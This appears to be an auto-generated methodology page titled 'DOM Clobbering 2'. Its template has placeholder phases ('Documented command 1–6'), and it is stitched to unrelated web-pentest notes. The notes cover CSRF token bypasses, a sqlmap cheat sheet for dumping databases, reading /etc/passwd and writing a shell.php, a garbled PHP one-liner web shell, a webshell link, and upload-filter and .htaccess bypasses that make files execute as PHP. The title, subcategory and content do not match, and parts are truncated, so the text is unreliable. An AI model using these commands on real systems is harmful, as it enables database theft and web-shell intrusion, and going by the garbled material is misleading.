# DOM Clobbering 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-67B180F98C5E7616`
> Repository: jesusgavancho/obsidian
> Original path: books/mmwpt.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/books/mmwpt.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for DOM Clobbering 2.

## Concept

Reproduce the documented solution for DOM Clobbering 2 and recover the flag.

## Objective

Reproduce the documented solution for DOM Clobbering 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, sqlmap, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** - Sometimes the CSRF tokens aren't validated, try sending a request without a token.
- Sometimes the CSRF tokens are not mapped to the user, try using another user's token.
- Sometimes the CSRF token's presence is required but the value can be left blank or random string of same length.
- Sometimes the CSRF tokens do not have sufficient randomness, try guessing them.

## Ch5 - SQLi

[sqlmap](https://github.com/sqlmapproject/sqlmap/wiki/Usage)

- technique: BEUSTQ
- dump:
 - `--current-user`
 - `--dbs`
 - `-D db_name --tables`
 - `-D db_name -T tbl_name --dump`
 - `-D db_name -T tbl_name --columns`
 - `-D db_name -T tbl_name --columns "col_name" --dump`
- `--wizard`
- `--dump-all`
- URL rewriting: uses \* as an injection point.
- Speeding up
 - `--threads 3`
 - `--null-connection`
 - `--keep-alive`
 - `--predict-output`
- Reading files
 - `--privileges`
 - `--file-read=/etc/passwd`
 - Ex. /var/www/config.inc , /var/www/html/config/config.inc.php
- Writing files
 - `--file-write=shell.php`
 - `--file-dest=/var/www/shell-php` 
 - PHP one-liner shell: `

php system($_GET[1337]); ?

`
- POST requests
 - `-u URL --data="params" -p param_to_test`
 - Save the request and `sqlmap.py -r requ

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** Multi-functional webshells: https://github.com/b374k/b374k

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** We can upload files such as HTML or SVG to get XSS.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
Bypassing protections:
- Case sensitive blacklisting `pHp`
- MIME content type `text/php` to `image/gif`
- Bad extension checks: `.jpg.php`

Upload this as `.htacess` file. It executes
any file containing _php.gif as a valid PHP.

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** If you upload this as `.htacess` then any file
with the extension `.lol` will execute as PHP.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
Embedding code in images: http://www.thexifer.net

Further reading
- https://www.idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks
- http://soroush.secproject.com/downloadable/iis-semicolon-report.pdf

## Ch7 - Metasploit and web

Metasploit modules
- Auxiliary: scanning, fuzzing
- Exploit: return a shell
- Encoder: cloak, obfuscate
- Payload: payload after exploit
- Others: Nops, post-exploitation

Metasploit for web

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `books/mmwpt.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/books/mmwpt.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
